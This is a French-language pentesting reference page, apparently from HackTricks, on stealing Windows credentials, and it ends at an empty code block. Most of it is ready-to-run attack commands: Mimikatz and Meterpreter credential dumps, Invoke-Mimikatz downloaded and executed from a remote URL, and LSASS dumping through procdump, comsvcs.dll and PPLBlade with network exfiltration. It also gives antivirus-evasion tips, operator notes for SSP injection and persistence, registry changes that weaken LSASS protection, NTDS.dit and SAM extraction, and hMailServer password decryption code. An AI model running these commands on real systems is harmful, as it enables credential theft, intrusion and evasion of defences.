# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Vol de mots de passe Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Identifiants Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Trouvez d’autres choses que Mimikatz peut faire sur** [**cette page**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Découvrez ici certaines protections possibles des identifiants.**](credentials-protections.md) **Ces protections pourraient empêcher Mimikatz d’extraire certains identifiants.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Identifiants avec Meterpreter

Utilisez le [**plugin Credentials**](https://github.com/carlospolop/MSF-Credentials) **que** j’ai créé pour **rechercher des mots de passe et des empreintes** sur la machine victime.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Contourner les antivirus

### Procdump + Mimikatz

Comme **Procdump de** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**est un outil Microsoft légitime**, il n’est pas détecté par Defender.\
Vous pouvez utiliser cet outil pour **vider la mémoire du processus lsass**, **télécharger le vidage mémoire** et **extraire** les **identifiants localement** à partir de ce vidage.

Vous pouvez également utiliser [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Ce processus est automatisé avec [SprayKatz](https://github.com/aas-n/spraykatz) : `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Remarque** : certains **antivirus** peuvent **détecter** comme **malveillante** l’utilisation de **procdump.exe pour vider la mémoire de lsass.exe**, car ils **détectent** la chaîne **« procdump.exe » et « lsass.exe »**. Il est donc **plus discret** de **transmettre** en **argument** le **PID** de lsass.exe à procdump **plutôt que** le **nom lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Vider la mémoire de lsass avec **comsvcs.dll**

Une DLL nommée **comsvcs.dll** , située dans `C:\Windows\System32`, est chargée de **vider la mémoire des processus** en cas de plantage. Cette DLL comprend une **fonction** nommée **`MiniDumpW`**, conçue pour être appelée à l’aide de `rundll32.exe`.\
Les deux premiers arguments sont sans importance, mais le troisième se divise en trois éléments. L’identifiant du processus à vider constitue le premier élément, l’emplacement du fichier de vidage représente le deuxième et le troisième élément doit impérativement être le mot **full**. Il n’existe aucune autre option.\
Après avoir analysé ces trois éléments, la DLL crée le fichier de vidage et y transfère la mémoire du processus spécifié.\
Il est possible d’utiliser **comsvcs.dll** pour vider la mémoire du processus lsass, ce qui évite d’avoir à téléverser et exécuter procdump. Cette méthode est décrite en détail à l’adresse [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

La commande suivante est utilisée pour l’exécution :

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Vous pouvez automatiser ce processus avec** [**lssasy**](https://github.com/Hackndo/lsassy).

**Invocation par ordinal :** `rundll32.exe` peut appeler le même export de `comsvcs.dll` sous le numéro `#+000024`, au lieu de nommer `MiniDump`. Dans le cas rapporté, `tasklist` et `find` ont permis d’identifier le PID de LSASS. Cela modifie la ligne de commande, pas les accès nécessaires pour effectuer un vidage de LSASS. Le fichier de sortie n’a pas besoin d’avoir l’extension `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Dump de lsass avec le Gestionnaire des tâches**

1. Faites un clic droit sur la barre des tâches, puis cliquez sur Gestionnaire des tâches
2. Cliquez sur Plus de détails
3. Recherchez le processus « Local Security Authority Process » dans l’onglet Processus
4. Faites un clic droit sur le processus « Local Security Authority Process », puis cliquez sur « Créer un fichier de vidage mémoire ».

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Dump de lsass avec procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) est un binaire signé par Microsoft qui fait partie de la suite [Sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Un vidage mémoire complet du système déjà existant, ou une copie compressée dans un dossier utilisateur accessible, peut conserver des données d’identification pour une analyse hors ligne. Des noms de fichiers tels que `MEMORY.DMP` et `MEMORY.7z` constituent uniquement des pistes à examiner : vérifiez leur provenance et leur accessibilité, et ne supposez pas qu’ils contiennent des identifiants utilisables ou à jour.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Extraction hors ligne d’identifiants à partir d’instantanés de VM

Une sauvegarde lisible d’une VM peut contenir une **image mémoire de la machine invitée**, même sans accès à la machine invitée en cours d’exécution ni à LSASS. Pour VMware, identifiez les métadonnées de l’instantané `.vmsn` et son fichier compagnon `.vmem`, s’il existe ; ne confondez ni l’un ni l’autre avec une image disque `.vmdk`. `VMkatz` analyse les fichiers d’instantané ou les entrées de répertoire de VM et peut récupérer dans la mémoire de la machine invitée des [identifiants de session de connexion Windows](credentials-mimikatz.md), tels que des hachages et des tickets. Il peut également examiner les disques virtuels à la recherche de données SAM/LSA. Le prérequis est l’accès aux fichiers de sauvegarde, et non des droits de débogage sur la VM en cours d’exécution.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

L’exemple du point de contrôle a permis de récupérer le hachage NT d’un compte Administrateur **local** à partir de l’instantané d’une VM autonome. L’authentification au domaine n’a été possible qu’après vérification d’une réutilisation distincte du mot de passe ; un hachage local provenant d’une sauvegarde ne constitue pas intrinsèquement un identifiant de domaine. Sur un hôte disposant de peu de mémoire, VMkatz peut analyser et libérer les pages progressivement, mais il peut tout de même être préférable de copier l’instantané sur un hôte d’analyse plus puissant.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Dump de lsass avec PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) est un outil de vidage des processus protégés qui prend en charge l’obfuscation des vidages mémoire et leur transfert vers des postes de travail distants sans les écrire sur le disque.

**Fonctionnalités clés** :

1. Contournement de la protection PPL
2. Obfuscation des fichiers de vidage mémoire pour échapper aux mécanismes de détection de Defender fondés sur les signatures
3. Téléversement du dump mémoire avec les méthodes d’envoi RAW et SMB sans l’écrire sur le disque (dump sans fichier)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – extraction de LSASS basée sur SSP sans MiniDumpWriteDump

Ink Dragon déploie un extracteur en trois étapes baptisé **LalsDumper** , qui n’appelle jamais `MiniDumpWriteDump` : les hooks EDR sur cette API ne se déclenchent donc jamais :<sup>[[3]](#references)</sup>

1. **Chargeur de l’étape 1 (`lals.exe`)** – recherche dans `fdp.dll` un espace réservé composé de 32 caractères `d` minuscules, le remplace par le chemin absolu de `rtu.txt`, enregistre la DLL modifiée sous le nom `nfdp.dll`, puis appelle `AddSecurityPackageA("nfdp","fdp")`. Cela force **LSASS** à charger la DLL malveillante en tant que nouveau fournisseur de prise en charge de la sécurité (SSP).
2. **Étape 2, dans LSASS** – lorsque LSASS charge `nfdp.dll`, la DLL lit `rtu.txt`, applique un XOR à chaque octet avec `0x20`, puis mappe le blob décodé en mémoire avant de transférer l’exécution.
3. **Extracteur de l’étape 3** – la charge utile mappée réimplémente la logique de MiniDump à l’aide de **appels système directs** résolus à partir de noms d’API hachés (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Un export dédié nommé `Tom` ouvre `%TEMP%\<pid>.ddt`, écrit un dump LSASS compressé dans le fichier, puis ferme le handle afin que l’exfiltration puisse avoir lieu ultérieurement.

Notes pour les opérateurs :

* Conservez `lals.exe`, `fdp.dll`, `nfdp.dll` et `rtu.txt` dans le même répertoire. L’étape 1 remplace l’espace réservé codé en dur par le chemin absolu de `rtu.txt` ; les séparer rompt donc la chaîne.
* L’enregistrement s’effectue en ajoutant `nfdp` à `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Vous pouvez ajouter vous-même cette valeur afin que LSASS recharge le SSP à chaque démarrage.
* Les fichiers `%TEMP%\*.ddt` sont des dumps compressés. Décompressez-les localement, puis utilisez Mimikatz/Volatility pour extraire les identifiants.
* L’exécution de `lals.exe` nécessite des droits d’administrateur/SeTcb pour que `AddSecurityPackageA` réussisse ; une fois l’appel terminé, LSASS charge le SSP malveillant de manière transparente et exécute l’étape 2.
* Supprimer la DLL du disque ne la décharge pas de LSASS. Supprimez l’entrée de registre et redémarrez LSASS (redémarrage du système), ou conservez-la pour une persistance à long terme.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Extraire les hachages SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Extraire les secrets LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Extraire le fichier NTDS.dit du contrôleur de domaine cible

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Extraire l’historique des mots de passe du fichier NTDS.dit du contrôleur de domaine cible

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Afficher l’attribut pwdLastSet de chaque compte NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Voler SAM et SYSTEM

Ces fichiers doivent se trouver dans **l’emplacement** _C:\windows\system32\config\SAM_ et _C:\windows\system32\config\SYSTEM._ Mais **vous ne pouvez pas simplement les copier de façon ordinaire** , car ils sont protégés.

### <span class="translation-source-anchor" id="from-registry"></span>Depuis le registre

Le moyen le plus simple de dérober ces fichiers consiste à en obtenir une copie depuis le registre :

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Téléchargez** ces fichiers sur votre machine Kali et **extrayez les hachages** avec :

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Cliché instantané de volume

Ce service permet de copier des fichiers protégés. Vous devez être administrateur.

Pour découvrir une autre méthode utilisant des instantanés déjà exposés sur un partage réseau lisible, consultez [Versions précédentes SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Utilisation de vssadmin

Le binaire vssadmin est disponible uniquement dans les versions de Windows Server.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Mais vous pouvez faire la même chose depuis **PowerShell**. Voici un exemple montrant **comment copier le fichier SAM** (le disque dur utilisé est « C: » et le fichier est enregistré dans C:\users\Public), mais vous pouvez procéder ainsi pour copier n’importe quel fichier protégé :

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Code tiré du livre : [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Enfin, vous pouvez également utiliser le [**script PowerShell Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) pour copier les fichiers SAM, SYSTEM et ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Identifiants Active Directory - NTDS.dit**

Le fichier **NTDS.dit** est considéré comme le cœur d’**Active Directory** ; il contient des données essentielles sur les objets utilisateur, les groupes et leurs appartenances. C’est là que sont stockés les **hachages de mots de passe** des utilisateurs du domaine. Ce fichier est une base de données **Extensible Storage Engine (ESE)** située dans **_%SystemRoom%/NTDS/ntds.dit_**.

Cette base de données contient trois tables principales :

- **Table des données** : cette table stocke les informations sur les objets tels que les utilisateurs et les groupes.
- **Table des liens** : elle suit les relations, comme l’appartenance aux groupes.
- **Table SD** : les **descripteurs de sécurité** de chaque objet y sont conservés, afin de garantir la sécurité et le contrôle d’accès des objets stockés.

Les recherches de Christoffer Andersson sur la couche base de données décrivent ces tables et leur comportement selon les versions plus en détail.<sup>[[8]](#references)</sup>

Windows utilise _Ntdsa.dll_ pour interagir avec ce fichier, et celui-ci est utilisé par _lsass.exe_. Une **partie** du fichier **NTDS.dit** peut alors se trouver **dans la mémoire de `lsass`** (vous pouvez probablement y trouver les données consultées le plus récemment, grâce au gain de performances apporté par un **cache**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Déchiffrement des hachages dans NTDS.dit

Le hachage est chiffré trois fois :

1. Déchiffrer la clé de chiffrement des mots de passe (**PEK**) à l’aide de la **BOOTKEY** et de **RC4**.
2. Déchiffrer le **hachage** à l’aide de **PEK** et de **RC4**.
3. Déchiffrer le **hachage** à l’aide de **DES**.

Le **PEK** a la **même valeur sur chaque contrôleur de domaine**, mais il est **chiffré** dans **NTDS.dit** avec le **BOOTKEY** propre à ce contrôleur de domaine, provenant de sa ruche **SYSTEM** . Par conséquent, l’extraction des identifiants nécessite à la fois **NTDS.dit** et **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Une [technique de redirection de la table des handles du noyau](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) distincte permet de copier un objet fichier NTDS déjà ouvert sans VSS, mais nécessite une primitive de lecture/écriture arbitraire dans le noyau du contrôleur de domaine.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Copier NTDS.dit à l’aide de Ntdsutil

Disponible depuis Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Vous pouvez également utiliser l’astuce de la [**copie instantanée de volume**](#stealing-sam-and-system) pour copier le fichier **ntds.dit** . N’oubliez pas que vous aurez également besoin d’une copie du **fichier SYSTEM** (là encore, [**extrayez-le du registre ou utilisez l’astuce de la copie instantanée de volume**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Extraire les hachages de NTDS.dit**

Une fois que vous avez **obtenu** les fichiers **NTDS.dit** et **SYSTEM** , vous pouvez utiliser des outils comme _secretsdump.py_ pour **extraire les hachages** :

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Vous pouvez également les **extraire automatiquement** à l’aide d’un compte administrateur de domaine valide :

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Pour les **fichiers NTDS.dit volumineux** , il est recommandé de les extraire avec [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Enfin, vous pouvez également utiliser le **module Metasploit** : _post/windows/gather/credentials/domain_hashdump_ ou **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Extraire les objets de domaine de NTDS.dit dans une base de données SQLite**

Les objets NTDS peuvent être extraits dans une base de données SQLite avec [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). L’outil extrait non seulement les secrets, mais aussi les objets complets et leurs attributs, afin de permettre des extractions d’informations supplémentaires lorsque le fichier NTDS.dit brut a déjà été récupéré.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

La ruche `SYSTEM` est facultative, mais permet le déchiffrement des secrets (hachages NT et LM, identifiants supplémentaires tels que les mots de passe en clair, les clés Kerberos ou d’approbation, et l’historique des mots de passe NT et LM). En plus d’autres informations, les données suivantes sont extraites : comptes d’utilisateurs et de machines avec leurs hachages, indicateurs UAC, horodatages de dernière connexion et de dernière modification du mot de passe, descriptions des comptes, noms, UPN, SPN, groupes et appartenances récursives, arborescence des unités organisationnelles et appartenances, domaines approuvés avec le type, la direction et les attributs des approbations...

## Lazagne

Téléchargez le binaire [ici](https://github.com/AlessandroZ/LaZagne/releases). Vous pouvez utiliser ce binaire pour extraire des identifiants de plusieurs logiciels.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Autres outils d’extraction des identifiants depuis SAM et LSASS

### Windows Credentials Editor (WCE)

Cet outil peut être utilisé pour extraire des identifiants de la mémoire. Téléchargez-le ici : [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Extraire les identifiants du fichier SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Extraire les identifiants du fichier SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Téléchargez-le ici :[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7), puis **exécutez-le** pour extraire les mots de passe.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Extraction des sessions RDP inactives et affaiblissement des contrôles de sécurité

Le RAT FinalDraft d’Ink Dragon comprend une tâche `DumpRDPHistory`, dont les techniques sont utiles à toute équipe de red team :<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Collecte de télémétrie de type DumpRDPHistory

* **Cibles RDP sortantes** – analysez chaque ruche utilisateur à `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Chaque sous-clé stocke le nom du serveur, `UsernameHint` et l’horodatage de la dernière écriture. Vous pouvez reproduire la logique de FinalDraft avec PowerShell :

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Traces RDP entrantes** – interrogez le journal `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` pour les ID d’événement **21** (connexion réussie) et **25** (déconnexion) afin de déterminer qui a administré la machine :

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Une fois que vous savez quel administrateur du domaine se connecte régulièrement, extrayez LSASS (avec LalsDumper/Mimikatz) tant que sa session **déconnectée** existe encore. Le repli de CredSSP vers NTLM laisse son vérificateur et ses jetons dans LSASS ; ils peuvent ensuite être rejoués via SMB/WinRM pour récupérer `NTDS.dit` ou établir une persistance sur les contrôleurs de domaine.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Rétrogradations du Registre ciblées par FinalDraft

Le même implant altère également plusieurs clés du Registre pour faciliter le vol d’identifiants :<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` désactive Restricted Admin pour les connexions RDP entrantes ; cela **n’** active pas le pass-the-hash via ce mode. La valeur `0` autorise Restricted Admin sur la machine de destination, mais le client doit demander `/RestrictedAdmin` ou utiliser une stratégie qui impose Restricted Admin.<sup>[[14]](#references)</sup> Un hachage seul ne confère pas de droits d’administrateur à distance ; voir [les prérequis d’authentification RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` désactive le filtrage des jetons UAC, de sorte que les administrateurs locaux obtiennent des jetons sans restriction sur le réseau.
* `DSRMAdminLogonBehavior=2` permet à l’administrateur DSRM de se connecter lorsque le contrôleur de domaine est en ligne, offrant aux attaquants un autre compte intégré à privilèges élevés.
* `RunAsPPL=0` supprime les protections PPL de LSASS, rendant l’accès à la mémoire trivial pour les outils d’extraction tels que LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Identifiants de configuration de hMailServer (après compromission)

Vérifiez les fichiers de configuration exacts `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` et `C:\ProgramData\hMailServer\hMailServer.ini` selon la disposition de l’installation. Une valeur `[Security] AdministratorPassword=` lisible et non vide est un hachage du mot de passe d’administration de hMailServer ; elle ne prouve pas l’existence d’un mot de passe Windows Administrator. Si cet identifiant est récupéré, tout rebond vers un compte Windows exige de vérifier indépendamment la réutilisation du mot de passe et les droits de connexion.

Pour les installations utilisant une base de données SQL CE, la valeur distincte `[Database] Password=` du fichier INI protège la base de données. Dans les installations anciennes, cette valeur est chiffrée avec Blowfish à l’aide de la clé statique `THIS_KEY_IS_NOT_SECRET` et d’inversions de l’endianness des mots de 4 octets. Utilisez la chaîne hexadécimale du fichier INI avec cet extrait Python :<sup>[[2]](#references)</sup>

Vérifiez d’abord que le compte actuel peut lire **à la fois** le fichier INI et la base de données SQL CE `.sdf` correspondante. Le mot de passe du fichier INI protège la base de données ; il est distinct des hachages des comptes de messagerie qui y sont stockés. Inspectez ou mettez à niveau une **copie** d’une base de données en cours d’utilisation, jamais le fichier actif.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Avec le mot de passe en clair, copiez la base de données SQL CE pour éviter les verrouillages de fichier, chargez le fournisseur 32 bits et effectuez une mise à niveau si nécessaire avant d’interroger les hachages :

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

La colonne `accountpassword` utilise le format de hachage de hMailServer (mode hashcat `1421`). Un mot de passe de boîte aux lettres déchiffré ne permet de rebondir vers un utilisateur Windows que si ce mot de passe est réutilisé par un compte local/de domaine et que ce compte dispose des droits de connexion à distance requis.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Interception du rappel de connexion LSA (LsaApLogonUserEx2)

Certains outils capturent les **mots de passe de connexion en clair** en interceptant le rappel de connexion LSA `LsaApLogonUserEx2`. L’idée consiste à intercepter ou à envelopper le rappel du package d’authentification afin de capturer les identifiants **lors de la connexion** (avant le hachage), puis de les écrire sur le disque ou de les renvoyer à l’opérateur. Cette technique est généralement mise en œuvre au moyen d’un utilitaire qui s’injecte dans LSA ou s’y enregistre, puis consigne chaque événement de connexion interactive ou réseau réussi, avec le nom d’utilisateur, le domaine et le mot de passe.<sup>[[1]](#references)</sup>

Remarques opérationnelles :
- Des droits d’administrateur local/SYSTEM sont nécessaires pour charger l’utilitaire dans le chemin d’authentification.
- Les identifiants capturés n’apparaissent qu’à l’occasion d’une connexion (interactive, RDP, de service ou réseau, selon le point d’interception).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Identifiants de connexion enregistrés dans SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) stocke les informations de connexion enregistrées dans un fichier `sqlstudio.bin` propre à chaque utilisateur. Des outils d’extraction spécialisés peuvent analyser le fichier et récupérer les identifiants SQL enregistrés. Dans les shells qui ne renvoient que la sortie des commandes, le fichier est souvent exfiltré en l’encodant en Base64 et en l’affichant sur la sortie standard.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Côté opérateur, reconstituez le fichier et exécutez l’outil d’extraction localement pour récupérer les identifiants :

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Vol de sessions et de cookies de navigateur via le protocole Chrome DevTools

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Vol de session Telegram Desktop `tdata`

Telegram Desktop conserve les données d’autorisation et d’état du compte dans son répertoire **`tdata`** . Une session copiée peut être chargée par un outil compatible pour s’authentifier sans le mot de passe du compte tant que l’autorisation reste valide ; si le chiffrement des données locales est activé, le voleur doit également disposer du code d’accès. Une session authentifiée peut alors exposer des données d’identité, des métadonnées sur les conversations et les appartenances, des messages et des médias téléchargeables.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Découverte et acquisition

Recherchez les installations classiques et portables ; les noms des packages du Microsoft Store varient, alors énumérez les répertoires de packages contenant `TelegramMessenge` et inspectez leur sous-arborescence `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
